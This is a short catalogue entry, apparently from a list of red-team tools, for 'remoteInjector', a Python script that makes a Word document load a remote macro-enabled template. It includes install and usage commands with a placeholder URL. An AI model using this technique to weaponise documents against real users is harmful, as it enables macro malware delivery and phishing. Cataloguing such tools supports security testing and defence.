---
name: "remoteInjector"
list_name: "remoteinjector"
url: "https://github.com/JohnWoodman/remoteinjector"
tagline: "Inject remote template link into word document"
order: 1
added: 2025-03-15
---

Injects link to remote word template into word document.

This Python-based utility modifies a .docx file’s settings.xml.rels link to a remote hosted .dotm template containing a VBA macro, executing when the document is opened and macros are enabled.

[Related Blog Post](https://john-woodman.com/research/vba-macro-remote-template-injection/)

**Install:** 

```bash
git clone https://github.com/JohnWoodman/remoteinjector;cd remoteinjector
```

**Usage:** 

```bash
python3 remoteinjector.py -w https://example.com/template.dotm example.docx
```
